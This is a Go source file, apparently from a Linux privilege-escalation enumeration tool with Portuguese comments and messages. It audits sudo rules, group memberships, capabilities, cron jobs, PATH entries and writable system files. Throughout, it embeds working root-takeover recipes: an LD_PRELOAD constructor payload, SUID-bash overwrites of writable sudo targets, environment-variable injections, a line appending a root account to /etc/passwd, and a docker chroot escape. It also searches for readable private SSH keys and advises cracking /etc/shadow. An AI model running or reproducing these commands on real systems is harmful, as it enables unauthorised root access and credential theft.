package main

import (
	"context"
	"fmt"
	"io/fs"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"
)

type ident struct {
	uid, gid int
	user     string
	host     string
	groups   []string
	homes    []string
}

func quemSou() ident {
	id := ident{uid: os.Getuid(), gid: os.Getgid()}
	id.host, _ = os.Hostname()
	if u, err := user.Current(); err == nil {
		id.user = u.Username
		if u.HomeDir != "" {
			id.homes = append(id.homes, u.HomeDir)
		}
		if gids, err := u.GroupIds(); err == nil {
			for _, g := range gids {
				if grp, err := user.LookupGroupId(g); err == nil {
					id.groups = append(id.groups, grp.Name)
				} else {
					id.groups = append(id.groups, g)
				}
			}
		}
	}
	if id.user == "" {
		id.user = strconv.Itoa(id.uid)
	}
	return id
}

func run(nome string, args ...string) (string, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, nome, args...)
	cmd.Stdin = nil
	out, err := cmd.CombinedOutput()
	if ctx.Err() == context.DeadlineExceeded {
		return string(out), false
	}
	return string(out), err == nil
}

func temBin(nome string) bool { return acharBin(nome) != "" }

func acharBin(nome string) string {
	if p, err := exec.LookPath(nome); err == nil {
		return p
	}
	for _, dir := range []string{"/usr/local/sbin", "/usr/sbin", "/sbin", "/usr/local/bin", "/usr/bin", "/bin"} {
		p := filepath.Join(dir, nome)
		if info, err := os.Stat(p); err == nil && !info.IsDir() && info.Mode().Perm()&0o111 != 0 {
			return p
		}
	}
	return ""
}

func (c *coletor) checarSudo() {
	if !temBin("sudo") {
		return
	}
	out, ok := run("sudo", "-n", "-l")
	if !ok || strings.Contains(out, "a password is required") ||
		strings.Contains(out, "may not run sudo") {
		out, ok = c.sudoListaComSenha()
		if !ok {
			return
		}
	}
	for _, a := range parseSudo(out, c.gtfo) {
		c.add(a)
	}
	c.checarAlvosDeSudoGravaveis()
	c.checarScriptsDeSudo()
}

func (c *coletor) sudoListaComSenha() (string, bool) {
	if !c.modoSenha {
		return "", false
	}
	argv := prefixoSudo(c, "-l")
	out, ok := rodar(10*time.Second, entradaSudo(c), argv[0], argv[1:]...)
	if !ok || strings.Contains(out, "may not run sudo") {
		return "", false
	}
	return out, true
}

func (c *coletor) checarAlvosDeSudoGravaveis() {
	vistos := map[string]bool{}
	for _, a := range c.achados {
		if a.FType != "privesc-sudo" && a.FType != "privesc-sudo-nogtfo" {
			continue
		}
		if a.Alvo == "" || vistos[a.Alvo] {
			continue
		}
		vistos[a.Alvo] = true
		sev := "high"
		if a.Sev == "crit" || strings.Contains(a.Detail, "sem senha") {
			sev = "crit"
		}
		switch {
		case podeEscrever(a.Alvo):
			c.add(Achado{
				FType: "privesc-sudo-escrevivel", Sev: sev,
				Title:  "alvo de sudo gravável: " + filepath.Base(a.Alvo),
				Detail: a.Alvo + " roda como root pelo sudo E é gravável por você: reescreva o conteúdo e chame pelo sudo",
				Cmds:   []string{"cp " + a.Alvo + " /tmp/orig && printf '#!/bin/sh\\nchmod +s /bin/bash\\n' > " + a.Alvo + " && sudo " + a.Alvo + "; cp /tmp/orig " + a.Alvo},
				Fonte:  "sudo -l + stat", Alvo: a.Alvo,
			})
		case podeEscrever(filepath.Dir(a.Alvo)):
			c.add(Achado{
				FType: "privesc-sudo-dir-escrevivel", Sev: sev,
				Title:  "diretório do alvo de sudo gravável: " + filepath.Dir(a.Alvo),
				Detail: a.Alvo + " roda como root pelo sudo e o diretório é gravável: troque o arquivo por outro (mv) e chame pelo sudo",
				Fonte:  "sudo -l + stat", Alvo: a.Alvo,
			})
		}
	}
}

func parseSudo(out string, gtfo *GTFO) []Achado {
	var achados []Achado
	var envKeep []string
	var comandosSetenv []string
	var primeiroCmd string
	primeiroNopass := false

	for _, linha := range strings.Split(out, "\n") {
		l := strings.TrimSpace(linha)
		if strings.Contains(l, "env_keep") || strings.Contains(l, "!env_reset") {
			envKeep = append(envKeep, varsPreservadas(l)...)
			continue
		}
		idx := strings.Index(l, ")")
		if !strings.HasPrefix(l, "(") || idx < 0 {
			continue
		}
		alvoUser := strings.Trim(l[1:idx], " ")
		resto := strings.TrimSpace(l[idx+1:])
		nopass := strings.Contains(resto, "NOPASSWD:")
		setenv := strings.Contains(resto, "SETENV:")
		resto = semTags(resto)

		if resto == "ALL" || resto == "ALL : ALL" || resto == "(ALL) ALL" {
			sev := "high"
			det := fmt.Sprintf("sudo como (%s) para QUALQUER comando", alvoUser)
			if nopass {
				sev = "crit"
				det += " sem senha"
			}
			if primeiroCmd == "" {
				primeiroCmd, primeiroNopass = "ALL", nopass
			}
			if setenv {
				comandosSetenv = append(comandosSetenv, "ALL")
			}
			achados = append(achados, Achado{
				FType: "privesc-sudo-all", Sev: sev,
				Title:  "sudo irrestrito: " + det,
				Detail: "acesso total ao usuário-alvo",
				Cmds:   []string{"sudo su -", "sudo -i"},
				Fonte:  "sudo -n -l", Alvo: "ALL",
			})
			continue
		}

		campos := strings.Fields(resto)
		if a, script, ok := regraComArgumentoFixo(alvoUser, campos, nopass); ok {
			if primeiroCmd == "" || (nopass && !primeiroNopass) {
				primeiroCmd, primeiroNopass = campos[0], nopass
			}
			if setenv {
				comandosSetenv = append(comandosSetenv, campos[0])
			}
			achados = append(achados, a)
			_ = script
			continue
		}

		for _, campo := range campos {
			if !strings.HasPrefix(campo, "/") {
				continue
			}
			if primeiroCmd == "" || (nopass && !primeiroNopass) {
				primeiroCmd, primeiroNopass = campo, nopass
			}
			if setenv {
				comandosSetenv = append(comandosSetenv, campo)
			}
			tecs := gtfo.tecnicasSudo(campo)
			sev := "med"
			det := fmt.Sprintf("sudo (%s) sobre %s", alvoUser, campo)
			if nopass {
				det += " sem senha"
			}
			var cmds []string
			if len(tecs) > 0 {
				sev = "crit"
				if !nopass {
					sev = "high"
				}
				for _, t := range tecs {
					cmds = append(cmds, t.Code)
				}
				det += " — técnica GTFOBins conhecida"
			}
			ftype := "privesc-sudo"
			if len(tecs) == 0 {
				ftype = "privesc-sudo-nogtfo"
				det += " (sem técnica no GTFOBins; verifique à mão)"
			}
			achados = append(achados, Achado{FType: ftype, Sev: sev, Title: "sudo permitido: " + filepath.Base(campo),
				Detail: det, Cmds: cmds, Fonte: "sudo -n -l", Alvo: campo})
		}
	}
	return append(achados, achadosDeAmbiente(envKeep, comandosSetenv, primeiroCmd, primeiroNopass)...)
}

func varsPreservadas(linha string) []string {
	if strings.Contains(linha, "!env_reset") {
		return []string{"*"}
	}
	var vars []string
	resto := linha
	for {
		i := strings.Index(resto, "env_keep")
		if i < 0 {
			return vars
		}
		resto = resto[i+len("env_keep"):]
		resto = strings.TrimSpace(resto)
		resto = strings.TrimPrefix(resto, "+")
		resto = strings.TrimPrefix(resto, "-")
		resto = strings.TrimSpace(strings.TrimPrefix(resto, "="))
		valor := resto
		if strings.HasPrefix(resto, `"`) {
			if j := strings.Index(resto[1:], `"`); j >= 0 {
				valor, resto = resto[1:1+j], resto[j+2:]
			}
		} else if j := strings.IndexAny(resto, ", \t"); j >= 0 {
			valor, resto = resto[:j], resto[j:]
		} else {
			resto = ""
		}
		for _, v := range strings.Fields(strings.ReplaceAll(valor, ",", " ")) {
			if v = strings.Trim(v, `"`); v != "" {
				vars = append(vars, v)
			}
		}
	}
}

func semTags(resto string) string {
	tags := []string{"NOPASSWD:", "PASSWD:", "SETENV:", "NOSETENV:", "NOEXEC:", "EXEC:",
		"LOG_INPUT:", "NOLOG_INPUT:", "LOG_OUTPUT:", "NOLOG_OUTPUT:", "MAIL:", "NOMAIL:",
		"FOLLOW:", "NOFOLLOW:", "INTERCEPT:", "NOINTERCEPT:"}
	resto = strings.TrimSpace(resto)
	for mudou := true; mudou; {
		mudou = false
		for _, t := range tags {
			if strings.HasPrefix(resto, t) {
				resto = strings.TrimSpace(strings.TrimPrefix(resto, t))
				mudou = true
			}
		}
	}
	return resto
}

var varsPerigosas = map[string]struct{ como, receita string }{
	"LD_PRELOAD": {"injeta uma .so no comando permitido: o construtor da biblioteca roda como root",
		"echo 'void __attribute__((constructor)) i(){setuid(0);system(\"/bin/bash -p\");}' > /tmp/p.c && gcc -shared -fPIC -o /tmp/p.so /tmp/p.c && sudo LD_PRELOAD=/tmp/p.so %s"},
	"LD_LIBRARY_PATH": {"substitui uma biblioteca que o comando carrega (veja ldd) por uma sua",
		"ldd %s   # escolha uma lib, recompile-a com um construtor e aponte LD_LIBRARY_PATH para ela"},
	"BASH_ENV": {"o bash não-interativo executa o arquivo apontado por BASH_ENV antes do script",
		"echo 'chmod +s /bin/bash' > /tmp/p.sh && sudo BASH_ENV=/tmp/p.sh %s"},
	"ENV": {"o sh POSIX executa o arquivo apontado por ENV antes do script",
		"echo 'chmod +s /bin/bash' > /tmp/p.sh && sudo ENV=/tmp/p.sh %s"},
	"PYTHONPATH": {"planta um módulo com o nome de um que o script importa; o import roda como root",
		"echo 'import os;os.system(\"chmod +s /bin/bash\")' > /tmp/m/<modulo>.py && sudo PYTHONPATH=/tmp/m %s"},
	"PERL5LIB": {"planta um .pm com o nome de um que o script usa", "sudo PERL5LIB=/tmp/m %s"},
	"PERLLIB":  {"planta um .pm com o nome de um que o script usa", "sudo PERLLIB=/tmp/m %s"},
	"RUBYLIB":  {"planta um .rb com o nome de um que o script requer", "sudo RUBYLIB=/tmp/m %s"},
	"RUBYOPT":  {"-e roda código arbitrário antes do script", "sudo RUBYOPT='-e exec(\"/bin/sh\")' %s"},
	"NODE_OPTIONS": {"--require carrega um módulo seu antes do script",
		"sudo NODE_OPTIONS='--require /tmp/p.js' %s"},
}

func achadosDeAmbiente(envKeep, setenv []string, cmd string, nopass bool) []Achado {
	if cmd == "" {
		return nil
	}
	alvo := cmd
	if alvo == "ALL" {
		alvo = "/bin/sh"
	}
	sev := "high"
	if nopass {
		sev = "crit"
	}
	origem := map[string]string{}
	anota := func(lista []string, de string) {
		for _, v := range lista {
			nome := strings.ToUpper(strings.TrimSpace(v))
			if nome == "*" {
				for n := range varsPerigosas {
					if origem[n] == "" {
						origem[n] = de
					}
				}
				continue
			}
			if _, perigosa := varsPerigosas[nome]; perigosa && origem[nome] == "" {
				origem[nome] = de
			}
		}
	}
	anota(envKeep, "env_keep")
	if len(setenv) > 0 {
		anota([]string{"*"}, "SETENV")
	}

	nomes := make([]string, 0, len(origem))
	for n := range origem {
		nomes = append(nomes, n)
	}
	sort.Strings(nomes)

	var achados []Achado
	for _, nome := range nomes {
		info := varsPerigosas[nome]
		receita := fmt.Sprintf(info.receita, alvo)
		como := info.como
		if origem[nome] == "env_keep" && !strings.HasPrefix(nome, "LD_") {
			receita = strings.Replace(receita, "sudo "+nome+"=", nome+"=", 1)
			if i := strings.LastIndex(receita, nome+"="); i >= 0 {
				if j := strings.Index(receita[i:], " "); j > 0 {
					receita = receita[:i+j] + " sudo" + receita[i+j:]
				}
			}
		} else if origem[nome] == "env_keep" {
			como += " (em sudo ≥1.9 a variável só passa na linha de comando, como acima; a forma `LD_PRELOAD=… sudo …` dos writeups só funciona em sudo antigo)"
		}
		achados = append(achados, Achado{
			FType: "privesc-sudo-env", Sev: sev,
			Title:  "sudo preserva " + nome + " (" + origem[nome] + ")",
			Detail: fmt.Sprintf("o sudo mantém %s do seu ambiente e você pode rodar %s: %s", nome, cmd, como),
			Cmds:   []string{receita},
			Fonte:  "sudo -l (Defaults env_keep / tag SETENV)",
			Alvo:   alvo, Var: nome,
		})
	}
	return achados
}

var gruposPerigosos = map[string]struct {
	sev, porque string
}{
	"docker": {"crit", "membro de docker monta / num container e vira root: docker run -v /:/mnt -it alpine chroot /mnt sh"},
	"lxd":    {"crit", "membro de lxd/lxc monta o host num container privilegiado e lê/escreve / como root"},
	"disk":   {"crit", "membro de disk lê e escreve os dispositivos de bloco: debugfs /dev/sda1, ou edita /etc/shadow via raw"},
	"shadow": {"high", "membro de shadow lê /etc/shadow — quebre os hashes offline"},
	"adm":    {"med", "membro de adm lê todos os logs: credenciais e tokens vazam em log de aplicação"},
	"video":  {"low", "membro de video lê o framebuffer: captura de tela do que está logado"},
	"sudo":   {"info", "membro de sudo — confira sudo -l; a senha do usuário abre root"},
	"wheel":  {"info", "membro de wheel — equivalente a sudo em RHEL/Arch"},
}

func (c *coletor) checarGrupos() {
	for _, g := range c.self.groups {
		if info, ok := gruposPerigosos[strings.ToLower(g)]; ok {
			var cmds []string
			switch strings.ToLower(g) {
			case "docker":
				cmds = []string{"docker run -v /:/mnt --rm -it alpine chroot /mnt sh"}
			case "disk":
				cmds = []string{"debugfs /dev/sda1   # depois: -R 'cat /etc/shadow'"}
			}
			c.add(Achado{
				FType: "privesc-group", Sev: info.sev,
				Title:  "grupo perigoso: " + g,
				Detail: info.porque, Cmds: cmds, Fonte: "id",
				Alvo: strings.ToLower(g),
			})
		}
	}
}

func (c *coletor) checarCapabilities() {
	getcap := acharBin("getcap")
	if getcap == "" {
		if !jsonOut {
			fmt.Fprintln(os.Stderr, "[i] getcap ausente: capabilities não enumeradas (confira à mão)")
		}
		return
	}
	out, _ := run(getcap, "-r", "/")
	for _, linha := range strings.Split(out, "\n") {
		l := strings.TrimSpace(linha)
		if l == "" {
			continue
		}
		caminho, caps, ok := strings.Cut(l, " ")
		if !ok {
			continue
		}
		perigosa := strings.Contains(caps, "cap_setuid") || strings.Contains(caps, "cap_setgid") ||
			strings.Contains(caps, "cap_dac_override") || strings.Contains(caps, "cap_dac_read_search") ||
			strings.Contains(caps, "cap_sys_admin") || strings.Contains(caps, "cap_sys_ptrace")
		tecs := c.gtfo.tecnicasCaps(caminho)
		sev := "low"
		if perigosa {
			sev = "med"
		}
		var cmds []string
		if len(tecs) > 0 && perigosa {
			sev = "high"
			for _, t := range tecs {
				cmds = append(cmds, t.Code)
			}
		}
		detalhe := caminho + " " + caps
		if temDAC, escreve := capsDAC(caps); temDAC {
			if _, _, interpretavel := dacDoCaminho(caminho); interpretavel {
				sev = "high"
				cmds = append(cmdsDACParaRelatorio(caminho, caps), cmds...)
				oque := "LER qualquer arquivo do sistema"
				if escreve {
					oque = "LER E ESCREVER qualquer arquivo do sistema"
				}
				detalhe += " — a capability faz o processo ignorar dono, grupo e modo, e o binário é um " +
					"interpretador: dá para " + oque + " (inclusive /root e /etc/shadow). " +
					"O uid NÃO muda: isto sozinho não é shell root"
				if escreve {
					detalhe += ", mas com escrita dá para gravar uma regra em /etc/sudoers.d e virar root"
				}
				detalhe += "."
			}
		}
		c.add(Achado{
			FType: "privesc-cap", Sev: sev,
			Title:  "capability em " + filepath.Base(caminho) + ": " + caps,
			Detail: detalhe, Cmds: cmds, Fonte: "getcap -r /",
			Alvo: caminho,
		})
		if temDAC, _ := capsDAC(caps); temDAC {
			if _, _, interpretavel := dacDoCaminho(caminho); interpretavel {
				c.lerComDAC(caminho, caps)
			}
		}
	}
}

var alvosSensiveis = []struct{ path, sev, porque string }{
	{"/etc/passwd", "crit", "gravável: acrescente uma linha de root com senha própria (openssl passwd)"},
	{"/etc/shadow", "crit", "gravável: troque o hash de root por um seu"},
	{"/etc/sudoers", "crit", "gravável: acrescente 'seu_user ALL=(ALL) NOPASSWD:ALL'"},
	{"/etc/crontab", "high", "gravável: agende um comando como root"},
	{"/etc/ld.so.preload", "crit", "gravável: injeta biblioteca em todo processo, inclusive de root"},
}

func (c *coletor) checarArquivosSensiveis() {
	for _, alvo := range alvosSensiveis {
		if podeEscrever(alvo.path) {
			var cmds []string
			if alvo.path == "/etc/passwd" {
				cmds = []string{"echo 'r00t:$(openssl passwd -1 senha):0:0::/root:/bin/bash' >> /etc/passwd"}
			}
			c.add(Achado{
				FType: "privesc-writable", Sev: alvo.sev,
				Title:  "arquivo sensível gravável: " + alvo.path,
				Detail: alvo.porque, Cmds: cmds, Fonte: "stat",
				Alvo: alvo.path,
			})
		}
	}
	for _, dir := range []string{"/etc/sudoers.d", "/etc/cron.d"} {
		if podeEscrever(dir) {
			c.add(Achado{
				FType: "privesc-writable", Sev: "crit",
				Title:  "diretório gravável: " + dir,
				Detail: "solte um arquivo aqui para injetar regra de sudo/cron como root",
				Fonte:  "stat", Alvo: dir,
			})
		}
	}
}

func (c *coletor) checarCron() {
	arquivos := []string{"/etc/crontab"}
	for _, dir := range []string{"/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"} {
		if ents, err := os.ReadDir(dir); err == nil {
			for _, e := range ents {
				arquivos = append(arquivos, filepath.Join(dir, e.Name()))
			}
		}
	}
	vistos := map[string]bool{}
	for _, f := range arquivos {
		conteudo, err := os.ReadFile(f)
		if err != nil {
			continue
		}
		for _, cam := range caminhosEmTexto(string(conteudo)) {
			if vistos[cam] || !ehScriptGravavel(cam) {
				continue
			}
			vistos[cam] = true
			c.add(Achado{
				FType: "privesc-cron", Sev: "high",
				Title:  "cron executa script gravável: " + cam,
				Detail: "referenciado em " + f + " — reescreva o script para virar root quando o cron rodar",
				Fonte:  f, Alvo: cam,
			})
		}
	}
}

func ehScriptGravavel(cam string) bool {
	if strings.HasPrefix(cam, "/dev/") || strings.HasPrefix(cam, "/proc/") || strings.HasPrefix(cam, "/sys/") {
		return false
	}
	info, err := os.Stat(cam)
	if err != nil || !info.Mode().IsRegular() {
		return false
	}
	return podeEscrever(cam)
}

func (c *coletor) checarPATH() {
	for _, dir := range filepath.SplitList(os.Getenv("PATH")) {
		if dir == "" || dir == "." {
			c.add(Achado{FType: "privesc-path", Sev: "med",
				Title:  "PATH contém diretório relativo ('.' ou vazio)",
				Detail: "binário plantado no diretório atual pode ser executado por um processo privilegiado",
				Fonte:  "$PATH"})
			continue
		}
		if souDono(dir) {
			continue
		}
		if podeEscrever(dir) {
			c.add(Achado{FType: "privesc-path", Sev: "high",
				Title:  "diretório de PATH do sistema gravável: " + dir,
				Detail: "plante um binário com nome de comando chamado por cron/serviço de root",
				Fonte:  "$PATH", Alvo: dir})
		}
	}
}

func souDono(p string) bool {
	info, err := os.Stat(p)
	if err != nil {
		return false
	}
	st, ok := info.Sys().(*syscall.Stat_t)
	return ok && int(st.Uid) == os.Getuid()
}

func (c *coletor) checarChavesECredenciais() {
	if c.self.uid != 0 && legivel("/etc/shadow") {
		c.add(Achado{FType: "privesc-shadow", Sev: "high",
			Title:  "/etc/shadow legível sem privilégio",
			Detail: "copie e quebre os hashes offline (hashcrack -f sha512crypt)",
			Fonte:  "/etc/shadow"})
	}
	for _, base := range []string{"/root/.ssh", "/home"} {
		buscarChavesSSH(base, c)
	}
}

func (c *coletor) checarVersoes() {
	if b, err := os.ReadFile("/proc/sys/kernel/osrelease"); err == nil {
		kernel := strings.TrimSpace(string(b))
		c.add(Achado{FType: "privesc-kernel", Sev: "info",
			Title:  "kernel " + kernel,
			Detail: "confira CVE de kernel para esta versão à mão; NÃO rode exploit de kernel sem querer derrubar o alvo",
			Fonte:  "/proc/sys/kernel/osrelease"})
	}
	if out, ok := run("sudo", "--version"); ok {
		if primeira := strings.SplitN(out, "\n", 2)[0]; primeira != "" {
			sev := "info"
			det := "compare com CVE-2021-3156 (Baron Samedit, <1.9.5p2) e CVE-2023-22809 (sudoedit)"
			if sudoVulnChroot(primeira) {
				sev = "high"
				det = "CVE-2025-32463 (CISA KEV): sudo 1.9.14–1.9.17 resolve caminhos sob -R/--chroot AINDA " +
					"parsando o sudoers — QUALQUER usuário local vira root plantando um /etc/nsswitch.conf falso no " +
					"chroot (não exige regra no sudoers). Corrigido em 1.9.17p1. Ver também CVE-2025-32462 (host option)."
			}
			c.add(Achado{FType: "privesc-sudo-version", Sev: sev,
				Title: strings.TrimSpace(primeira), Detail: det, Fonte: "sudo --version"})
		}
	}
	c.checarUserns()
}

func sudoVulnChroot(linha string) bool {
	i := strings.Index(linha, "1.9.")
	if i < 0 {
		return false
	}
	resto := linha[i+4:]
	j := 0
	for j < len(resto) && resto[j] >= '0' && resto[j] <= '9' {
		j++
	}
	if j == 0 {
		return false
	}
	minor, _ := strconv.Atoi(resto[:j])
	if minor < 14 || minor > 17 {
		return false
	}
	if minor == 17 {
		p := 0
		if j < len(resto) && (resto[j] == 'p' || resto[j] == 'P') {
			k := j + 1
			for k < len(resto) && resto[k] >= '0' && resto[k] <= '9' {
				k++
			}
			p, _ = strconv.Atoi(resto[j+1 : k])
		}
		return p == 0
	}
	return true
}

func (c *coletor) checarUserns() {
	for _, p := range []string{"/proc/sys/kernel/unprivileged_userns_clone", "/proc/sys/user/max_user_namespaces"} {
		b, err := os.ReadFile(p)
		if err != nil {
			continue
		}
		v := strings.TrimSpace(string(b))
		if v != "" && v != "0" {
			c.add(Achado{FType: "privesc-userns", Sev: "info",
				Title: "namespaces de usuário sem privilégio habilitados (" + p + "=" + v + ")",
				Detail: "amplia muito a superfície de LPE de kernel (nf_tables CVE-2024-1086, ipset CVE-2024-53141, " +
					"overlayfs, n_gsm). Cruze com a versão do kernel; desligar: sysctl kernel.unprivileged_userns_clone=0",
				Fonte: p})
			return
		}
	}
}

func caminhosEmTexto(s string) []string {
	var out []string
	visto := map[string]bool{}
	for _, campo := range strings.FieldsFunc(s, func(r rune) bool {
		return r == ' ' || r == '\t' || r == '\n' || r == '\r' || r == '&' || r == ';' || r == '|'
	}) {
		if strings.HasPrefix(campo, "/") && len(campo) > 1 && !visto[campo] {
			visto[campo] = true
			out = append(out, campo)
		}
	}
	return out
}

func buscarChavesSSH(base string, c *coletor) {
	_ = filepath.WalkDir(base, func(p string, d fs.DirEntry, err error) error {
		if err != nil || c.expirou() {
			if c.expirou() {
				return filepath.SkipAll
			}
			return nil
		}
		if d.IsDir() {
			if d.Name() != ".ssh" && p != base && strings.Count(p, "/") > strings.Count(base, "/")+2 {
				return filepath.SkipDir
			}
			return nil
		}
		nome := d.Name()
		if (strings.HasPrefix(nome, "id_") && !strings.HasSuffix(nome, ".pub")) || nome == "id_rsa" {
			if b, err := os.ReadFile(p); err == nil && strings.Contains(string(b), "PRIVATE KEY") {
				c.add(Achado{FType: "privesc-sshkey", Sev: "high",
					Title:  "chave SSH privada legível: " + p,
					Detail: "use como -i para logar como o dono da chave",
					Fonte:  p, Alvo: p})
			}
		}
		return nil
	})
}
